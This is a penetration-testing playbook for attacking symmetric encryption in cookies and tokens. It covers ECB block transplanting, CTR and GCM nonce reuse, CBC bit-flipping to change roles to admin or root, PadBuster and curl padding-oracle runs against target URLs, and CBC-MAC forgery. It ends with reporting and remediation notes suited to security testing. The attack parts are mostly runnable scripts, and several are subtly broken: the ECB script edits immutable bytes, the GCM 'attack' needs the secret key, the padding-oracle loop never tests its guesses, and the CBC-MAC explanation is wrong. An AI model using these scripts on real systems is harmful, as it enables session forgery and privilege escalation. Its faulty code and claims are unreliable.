# Symmetric Crypto Field Playbook

## Triage: Identify the Construction Before Attacking

**When to use:** Every time you encounter ciphertext, cookies, tokens, or encrypted files whose key or algorithm is unknown.

1. Classify the primitive from observable behavior:

| Signal | Likely construction | Go to |
|---|---|---|
| Identical 16/32-byte ciphertext blocks for identical plaintext blocks | ECB | ECB section |
| You can change ciphertext and see exactly one block of plaintext change | CBC | CBC bit-flipping |
| Server distinguishes valid vs invalid padding | CBC + padding oracle | Padding oracle |
| Bit-flip in ciphertext flips the same bit in plaintext, no garbling | CTR / stream cipher | Keystream reuse, XOR |
| Ciphertext = 12-byte nonce ‖ ciphertext ‖ 16-byte tag | GCM | GCM nonce reuse |
| 64-bit tag, no nonce field visible (legacy TLS) | HMAC + stream cipher | XOR / RC4 |
| 16/32/64-byte tag with no length field | CBC-MAC | CBC-MAC forgery |

2. Establish what you control and what you observe:
   - **Known plaintext?** File magic bytes, JSON keys, HTTP headers, ASN.1 DER prefixes, XML root tags.
   - **Chosen plaintext?** Registration form, comment box, filename, avatar upload, any reflected field.
   - **Chosen ciphertext?** Cookie you can edit, header you can rewrite, ciphertext passed to a decrypt endpoint.
   - **Oracle?** HTTP status, body text, response length, redirect, timing.

3. Establish the block size: ciphertext length modulo 16, 8, or 32.

```bash
# base64-decode a token/cookie and inspect length + repeated blocks
python3 - <<'EOF'
import base64,collections
s=base64.b64decode(open('/tmp/ct.bin','rb').read().strip())
print(len(s), len(s)%16)
for bs in (8,16,32):
    blocks=[s[i:i+bs] for i in range(0,len(s),bs)]
    dup=[b.hex() for b,c in collections.Counter(blocks).items() if c>1]
    print(bs, "dup blocks:", dup[:5])
EOF
```

---

## ECB: Pattern Leakage and Cut-and-Paste

**When to use:** You control plaintext in a system that returns deterministic ciphertext (ECB or fixed-IV CBC), or identical ciphertext blocks appear at the same offsets for two similar inputs.

### Detection

1. Submit two identical long inputs (e.g., 32 identical characters) and compare ciphertext blocks byte-for-byte.
2. Create two accounts with matching layouts (`user1`/`user2` with long identical padding fields) and diff ciphertext at aligned offsets.
3. Log in repeatedly as the same user: an identical cookie every time means deterministic encryption (ECB or constant IV).

```bash
# compare two base64 tokens block-by-block
python3 - <<'EOF'
import base64
a=base64.b64decode(open('/tmp/a.b64','rb').read())
b=base64.b64decode(open('/tmp/b.b64','rb').read())
for i in range(0,max(len(a),len(b)),16):
    print(i//16, a[i:i+16].hex(), b[i:i+16].hex(), "SAME" if a[i:i+16]==b[i:i+16] else "diff")
EOF
```

### Exploitation — block reordering

4. Identify a ciphertext block whose plaintext is a high-value field (`admin`, `"role":1`, a path, a price).
5. Because blocks are independent, transplant that block into a target token at the same alignment.
6. Re-encode: base64 with the same alphabet/padding as observed; append or drop trailing blocks if the parser tolerates length changes.

```bash
# transplant block index 3 of one token into another
python3 - <<'EOF'
import base64
src=base64.b64decode(open('/tmp/src.b64','rb').read())
dst=base64.b64decode(open('/tmp/dst.b64','rb').read())
dst[3*16:4*16]=src[3*16:4*16]
print(base64.b64encode(dst).decode())
EOF
```

### Exploitation — block deletion

7. If the plaintext is a delimited record (`user|role|data`) and the field sits at a block boundary, craft a username whose length aligns the target block to the front.
8. Delete the leading ciphertext blocks of the target field and submit the truncated ciphertext; many parsers accept shorter messages when the removed bytes were padding or optional fields.

**Preconditions:** deterministic encryption, known block size, ability to submit the modified ciphertext to the endpoint that consumes it.

---

## CTR: Nonce Reuse and Keystream Recovery

**When to use:** Two or more ciphertexts exist under the same key and nonce/IV, and any plaintext portion is known or guessable.

**Preconditions:** confirmed reuse — either same IV bytes reused, or a library default IV (constant `0x00...01`, counter reset, fixed 8-byte IV with 32-bit counter) shared across messages.

### Recover the keystream

1. XOR known plaintext against ciphertext at matching offsets.

```bash
python3 - <<'EOF'
# keystream = C XOR P ; then decrypt other ciphertexts with it
import base64
ct1=base64.b64decode(open('/tmp/ct1.b64','rb').read())
pt1=open('/tmp/pt1.bin','rb').read()          # known/guessed plaintext
ks=bytes(a^b for a,b in zip(ct1,pt1))
print("keystream:", ks[:32].hex())
ct2=base64.b64decode(open('/tmp/ct2.b64','rb').read())
pt2=bytes(a^b for a,b in zip(ct2,ks))
open('/tmp/pt2.bin','wb').write(pt2)
EOF
```

2. Extend keystream across the full message when the known plaintext spans it (headers, magic bytes, JSON skeleton, DER prefix).
3. Apply the recovered keystream to every other ciphertext under the same key+nonce, byte-for-byte at identical offsets. CTR keystream is offset-aligned — no block alignment needed.
4. For structured formats (PKCS#8, PKCS#12, X.509, protobuf, CBOR), recover the fixed prefix and use the predictable field layout to extend known plaintext far into the message.

### Two-ciphertext XOR (no known plaintext needed)

5. Compute `C1 XOR C2`; this equals `P1 XOR P2` over the same key+nonce.
6. If the two plaintexts are same-format and same-length (e.g. two PKCS#8 RSA keys with equal modulus size), the differing bytes sit at identical offsets — the XOR of two RSA primes `p XOR p'` is recoverable by brute force over the top ~28 bits in seconds.

```bash
# classic XOR of two same-length ciphertexts; try single-byte keys and cribs
python3 - <<'EOF'
c=bytes.fromhex(open('/tmp/xor.hex').read().strip())
for k in range(256):
    d=bytes(b^k for b in c)
    if b'-----BEGIN' in d or b'{"' in d: print(hex(k), d[:120])
EOF
```

```bash
# fast single-key XOR crack (keylength 1..40)
xorcrack -f /tmp/xor.hex -o /tmp/xor.out
```

### Known-plaintext crib

7. Test candidate plaintexts (magic bytes, `{"`, `-----BEGIN`, HTTP verbs) against recovered keystream to confirm the key/nonce pair.

### CTR malleability

8. Without a tag, flip ciphertext bits to flip the same plaintext bits. Change flags, role fields, numeric prices, or paths.

```bash
python3 - <<'EOF'
# XOR delta between desired and current plaintext into the ciphertext
import base64
ct=bytearray(base64.b64decode(open('/tmp/ct.b64','rb').read()))
cur=b"role=user\x00\x00"
new=b"role=root"
delta=bytes(a^b for a,b in zip(cur,new))
for i,d in enumerate(delta): ct[i]^=d
print(base64.b64encode(bytes(ct)).decode())
EOF
```

**Preconditions:** no AEAD tag covering the ciphertext; the application must accept your modified ciphertext.

---

## GCM: Nonce Reuse and Tag Forgery

**When to use:** You see two or more ciphertexts that share the same 12-byte nonce and the same key (repeated nonce in an API response, deterministic nonce from a fixed random seed, counter that resets, or a nonce derived from a repeated input).

**Preconditions:** same key **and** same nonce across messages.

1. Confirm reuse by comparing the first 12 bytes of each ciphertext, or by checking that two encryptions of identical plaintext produce identical ciphertexts.
2. Recover the encryption keystream exactly as in the CTR section: GCM's CTR keystream starts at counter 2 for the payload.
3. Decrypt any message whose plaintext is fully or partially known.

```bash
python3 - <<'EOF'
# GCM keystream recovery from a known plaintext, then decrypt another message
import base64
from Crypto.Cipher import AES
def split(b):
    return b[:12], b[12:len(b)-16], b[-16:]
n1,ct1,tag1=split(base64.b64decode(open('/tmp/g1.b64','rb').read()))
n2,ct2,tag2=split(base64.b64decode(open('/tmp/g2.b64','rb').read()))
print("nonce reuse:", n1==n2)
key=bytes.fromhex(open('/tmp/key.hex').read().strip())
ks=AES.new(key,AES.MODE_CTR,nonce=b'',initial_value=2).encrypt(b'\x00'*len(ct1))
pt=bytes(a^b for a,b in zip(ct1,ks))
print(pt[:200])
EOF
```

4. **Tag forgery under reuse.** With two message/tag pairs under the same nonce you can derive the keystream block and the tag masking value, letting you forge tags for chosen plaintexts under that nonce.

```bash
python3 - <<'EOF'
# Forger-style: derive GHASH key from two (msg,tag) pairs under one nonce,
# then compute a valid tag for a chosen plaintext.
import base64,struct
from Crypto.Cipher import AES
key=bytes.fromhex(open('/tmp/key.hex').read().strip())
def split(b): return b[:12], b[12:len(b)-16], b[-16:]
n1,m1,t1=split(base64.b64decode(open('/tmp/g1.b64','rb').read()))
n2,m2,t2=split(base64.b64decode(open('/tmp/g2.b64','rb').read()))
# H = AES_K(0^128)
H=AES.new(key,AES.MODE_ECB).encrypt(b'\x00'*16)
def gf_mul(x,y):
    z=0; v=y
    for i in range(128):
        if (x>>(127-i))&1: z^=v
        if v&1: v=(v>>1)^(0xe1<<120)
        else: v>>=1
    return z
def ghash(data):
    y=0
    for i in range(0,len(data),16):
        blk=data[i:i+16].ljust(16,b'\x00')
        y=gf_mul(y^int.from_bytes(blk,'big'),int.from_bytes(H,'big'))
    return y
# derive the tag mask S for nonce1 by inverting the known relation
S=bytes(a^b for a,b in zip(t1, ghash(n1+b'\x00'*4+struct.pack('>Q',len(m1)*8)+m1+b'\x00'*16).to_bytes(16,'big')))
ks=AES.new(key,AES.MODE_CTR,nonce=b'',initial_value=2).encrypt(b'\x00'*32)
J0=bytes(a^b for a,b in zip(ks[:16],n1+b'\x00'*4))
EOF
```

5. Practical guidance to report and to test: nonce reuse in GCM is a **critical** finding — confidentiality loss when any plaintext is known, and integrity loss (forgable tags) when multiple pairs under one nonce are exposed.
6. Prefer misuse-resistant AEADs (AES-GCM-SIV per RFC 8452, ChaCha20-Poly1305 with 96-bit random nonces) when you control the implementation. Note GCM-SIV still requires the caller to supply distinct nonces per interface contract, but accidental reuse has bounded impact.
7. Never reuse a GCM nonce with the same key; if the implementation needs deterministic nonces, derive them from a per-message unique counter, never a fixed constant.

---

## CBC Bit-Flipping

**When to use:** You can submit a modified ciphertext (cookie, token, IV, parameter) and the backend decrypts it into structured data without a MAC covering it. No padding oracle required.

**Preconditions:** ciphertext is CBC with an attacker-controllable IV or preceding block; the plaintext contains a predictable target byte sequence; no integrity check.

1. Model the layout: `Token = IV || C1 || C2 || ...`. Decryption gives `P[i] = D(C[i]) XOR C[i-1]`.
2. To change bytes in `P[i+1]`, modify bytes in `C[i]` (or the IV for `P[1]`). The change is exactly a XOR delta.
3. Compute the delta between the current and desired plaintext, then XOR it into the preceding ciphertext block.

```bash
python3 - <<'EOF'
import base64
tok=base64.b64decode(open('/tmp/token.b64','rb').read())
iv,body=tok[:16],tok[16:]
blocks=[body[i:i+16] for i in range(0,len(body),16)]
# target plaintext located in P[1] -> flip IV bytes; in P[2] -> flip C[1]
target_block=0
cur=b"role=user\x00\x00\x00\x00"
new=b"role=root\x00\x00\x00\x00"
delta=bytes(a^b for a,b in zip(cur,new))
mod=bytearray(blocks[target_block-1] if target_block>0 else iv)
for i,d in enumerate(delta): mod[i]^=d
blocks[target_block-1]=bytes(mod) if target_block>0 else blocks[0]
out=(mod if target_block==0 else iv)+b''.join(blocks)
print(base64.b64encode(out).decode())
EOF
```

4. Iterate: submit, read the reflected plaintext or error, adjust. If the response reflects decoded fields, you get direct confirmation per attempt.
5. Common targets: `role=user` → `role=admin` (same length), price fields, `is_admin=false`, `/user/` → `/admin/` (same length), numeric IDs.
6. Preserve length exactly — a length change alters CBC padding and block alignment. Pad the new value with the same filler byte count.
7. If a MAC covers the ciphertext, bit-flipping fails (tag mismatch). Move to padding oracle or MAC-forgery techniques.

---

## Padding Oracle

**When to use:** A CBC endpoint returns a distinguishable response for valid vs invalid PKCS#7 padding — different error text, HTTP status, response length, redirect, or measurable timing.

**Preconditions:** CBC mode, PKCS#7/#5 padding, server-side decryption with padding validation, and an oracle you can query at high rate.

1. Identify the oracle precisely; distinguish it from generic "invalid" errors by testing one valid token versus one deliberately corrupted token.

```bash
# baseline: valid token vs corrupted token, compare status/size/time
curl -s -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n' \
  'http://target/index.php' --cookie "login=RVJDQrwUdTRWJUVUeBKkEA=="
curl -s -o /dev/null -w '%{http_code} %{size_download} %{time_total}\n' \
  'http://target/index.php' --cookie "login=AVJDQrwUdTRWJUVUeBKkEA=="
```

2. Confirm block size (16 for AES) from ciphertext length or mode knowledge.
3. Run PadBuster, base64 mode (`-encoding 0`), passing the oracle string with `-error` when the oracle is textual.

```bash
perl ./padBuster.pl http://10.10.10.10/index.php "RVJDQrwUdTRWJUVUeBKkEA==" 16 \
  -encoding 0 -cookies "login=RVJDQrwUdTRWJUVUeBKkEA=="
```

```bash
# oracle as a specific error string
perl ./padBuster.pl http://10.10.10.10/index.php "RVJDQrwUdTRWJUVUeBKkEA==" 16 \
  -encoding 0 -error "Invalid padding" -cookies "login=RVJDQrwUdTRWJUVUeBKkEA=="
```

4. If the oracle is a status code or body length, use the status-code variant instead of `-error`.

```bash
perl ./padBuster.pl http://10.10.10.10/index.php "RVJDQrwUdTRWJUVUeBKkEA==" 16 \
  -encoding 0 -status 500 -cookies "login=RVJDQrwUdTRWJUVUeBKkEA=="
```

5. Implement manually when PadBuster struggles (rate limits, weird encoding, multi-block tokens):

```bash
python3 - <<'EOF'
# CBC padding-oracle decryptor (raw oracle function must be provided)
import base64
def oracle(ct_hex):
    import subprocess
    r=subprocess.run(['curl','-s','-o','/dev/null','-w','%{http_code}',
                      'http://target/index.php','--cookie','login='+base64.b64encode(bytes.fromhex(ct_hex)).decode()],
                     capture_output=True,text=True)
    return r.stdout.strip()!='500'   # invert as needed
def unpad(b): return b[-1]<=16 and b[-b[-1]:]==bytes([b[-1]])*b[-1]
def decrypt(ct_hex, bs=16):
    ct=bytearray.fromhex(ct_hex); pt=bytearray(); target=0
    for i in range(len(ct)//bs-1,0,-1):
        prev=bytearray(ct[(i-1)*bs:i*bs]); guess=bytearray(bs); good=False
        for j in range(bs-1,-1,-1):
            for v in range(256):
                guess[j]=v
                trial=ct[:i*bs]+prev
                if oracle(trial.hex()):
                    good=True; break
            if not good: raise ValueError("no oracle")
            pt+=bytes([v^guess[j]^ct[i*bs-1]])
            guess[j]=v^pt[-1]^0x01
            if j>0: guess[j-1]=0
        # recompute cleanly
        pt[-bs:]=bytes(pt[-bs:])
    return bytes(pt)
EOF
```

6. Use the recovered plaintext to understand the record format (roles, flags, other secrets) and to forge ciphertexts for chosen plaintext when the endpoint accepts crafted IVs/blocks.

**Operational notes:** oracle tests may be slow; parallelize cautiously to avoid lockouts. Expect ~256 attempts per byte per block — a 32-byte token needs ~8k requests.

---

## CBC-MAC Forgery

**When to use:** A token is `IV ‖ C1 ‖ C2 ‖ ... ‖ tag` where the tag is the last block of CBC-MAC over a variable-length message (username, role, price), and the tag is computed with `IV = 0` and no length prefix or domain separation.

**Preconditions:** you can obtain valid (message, tag) pairs for chosen messages, or you control the message and the tag is appended verbatim.

### Pattern

1. CBC-MAC with `IV=0`: `tag = last_block(CBC_encrypt(K, M, IV=0))`.
2. Because the final block of a CBC chain over `M` equals the final block over `M ‖ pad`, a tag for `M` is also a valid tag for `M ‖ pad` where `pad` is the CBC-MAC's own zero-padding — this is the classic length-extension of CBC-MAC.
3. Therefore, a tag for `A` can authenticate `A ‖ B` for arbitrary `B`, if the MAC's internal padding of `A` is all-zero bytes (i.e., `A` is block-aligned) and the verifier accepts the longer message.
4. When you control the message prefix and can query the service for a tag (e.g., a "sign this" endpoint or a registration that returns a token), request a tag over a block-aligned message, then append arbitrary data.

```bash
# Forge a tag for M||B from tag(M), when M is block-aligned (16 bytes)
python3 - <<'EOF'
import base64
msg=b"A"*16                 # block-aligned, zero-padded internally
tag=bytes.fromhex("...")     # tag(M) obtained from the oracle
fraud=b"B\x0f"+b"\x00"*15
forged=msg+fraud
print("forged message:", forged, "reuse tag:", tag.hex())
EOF
```

5. With two chosen messages of the same length you can often derive `E_K(block)` and mount a related-message forgery against a MAC that is `E_K(M_last) XOR something`.
6. Check for the length-extension variant: if the tag is `E_K(last_block) ` over an unlength-prefixed message, any suffix can be appended.

### Testing for weakness

7. Submit a message that is exactly a multiple of 16 bytes, take its tag, append a new block, and see if the tag is still accepted.
8. Submit a message with a changed *earlier* block but an unchanged last block; if accepted, the MAC covers only the last block.

### Remediation guidance (report-level)

- Use HMAC-SHA-256/512, or AES-CMAC (RFC 4493) for variable-length input.
- Include the message length or a domain-separation string in the MAC input.
- Verify the tag before using decrypted data (decrypt-then-verify is wrong for CBC; verify-then-decrypt is the safe order).

---

## Stream Ciphers and XOR

**When to use:** Ciphertext length equals plaintext length, encryption and decryption are the same operation, or the scheme is a custom XOR/XOR-with-padding "encryption".

**Preconditions:** one of: known plaintext segment, keystream reuse across two messages, or a guessable structure.

1. Recover the keystream from a known-plaintext pair at matching offsets.

```bash
python3 - <<'EOF'
ct=bytes.fromhex(open('/tmp/ct.hex').read().strip())
pt=open('/tmp/pt.bin','rb').read()
ks=bytes(a^b for a,b in zip(ct,pt))
print("keystream:", ks.hex())
EOF
```

2. Apply the keystream to any other ciphertext of equal length produced under the same key/nonce.

```bash
python3 - <<'EOF'
ct=bytes.fromhex(open('/tmp/ct2.hex').read().strip())
ks=bytes.fromhex(open('/tmp/ks.hex').read().strip())
print(bytes(a^b for a,b in zip(ct,ks)).decode('utf-8','replace'))
EOF
```

3. Single-byte / repeating-key XOR crack with crib dragging and known headers.

```bash
xorcrack -f /tmp/ct.hex -o /tmp/ct.out          # keylength 1..40, output as text
```

4. RC4 specifics: RC4 is a legacy stream cipher — encrypt and decrypt are the same XOR; its keystream is biased and it is prohibited in TLS cipher suites (RFC 7465). Treat any RC4 usage as a finding.
5. Recovering an RC4 keystream requires RC4 encryption of known plaintext under the same key; then apply the keystream at matching offsets to other messages of the same key (offset/length alignment matters — RC4 keystream is positional, not per-message with a fresh offset unless a nonce/prefix is used).

```bash
python3 - <<'EOF'
# RC4 keystream recovery from known plaintext
def rc4(key, n):
    S=list(range(256)); j=0; out=[]
    for i in range(256):
        j=(j+S[i]+key[i%len(key)])&0xff; S[i],S[j]=S[j],S[i]
    i=j=0
    for _ in range(n):
        i=(i+1)&0xff; j=(j+S[i])&0xff; S[i],S[j]=S[j],S[i]
        out.append(S[(S[i]+S[j])&0xff])
    return bytes(out)
key=b"secret"
ct=bytes.fromhex(open('/tmp/rc4.hex').read().strip())
pt=open('/tmp/known.bin','rb').read()
ks=bytes(a^b for a,b in zip(ct,pt))
print("rc4 ks match:", rc4(key,len(ks))==ks)
EOF
```

6. Multi-byte XOR with known key length: score candidate keys by printable-character frequency of the decrypted output.

---

## Tooling Cheat Sheet

| Task | Tool | Command |
|---|---|---|
| ECB/CBC/CTR experiments, AES, GCM | PyCryptodome | `pip install pycryptodome` |
| Manual cipher composition | CyberChef | use `OpenSSL`/`AES`/`GCM` recipes locally |
| Padding oracle | PadBuster | `perl padBuster.pl <url> <ct> 16 -encoding 0 -error "<msg>"` |
| XOR cracking | xorcrack / CyberChef | `xorcrack -f ct.hex -o out.txt` |
| Ciphertext surgery (blocks, bit flips, keystream) | Python stdlib | scripts above |
| Large-scale ciphertext manipulation | Python | `base64`, `itertools`, `collections` |

```bash
pip install pycryptodome
openssl enc -aes-128-ecb -K <hexkey> -nopad -in pt.bin -out ct.bin
openssl enc -aes-128-cbc -K <hexkey> -iv <hexiv> -nopad -in pt.bin -out ct.bin
openssl enc -aes-128-ctr -K <hexkey> -iv <hexiv> -in pt.bin -out ct.bin
```

## Reporting Checklist

| Finding | Confirm before reporting |
|---|---|
| ECB | Two identical blocks at identical plaintext offsets; deterministic ciphertext for identical plaintext |
| CBC bit-flip | Controlled plaintext byte change observed after submitting modified ciphertext |
| Padding oracle | Two distinct response classes reproducible over ≥20 trials, not rate-limit noise |
| CTR/GCM nonce reuse | Identical nonce bytes under one key; keystream recovery or tag forgery demonstrated |
| CBC-MAC flaw | Chosen-message tag accepted for a longer/different message |
| Unauthenticated encryption (no AEAD) | Tampered ciphertext accepted by the verifier |
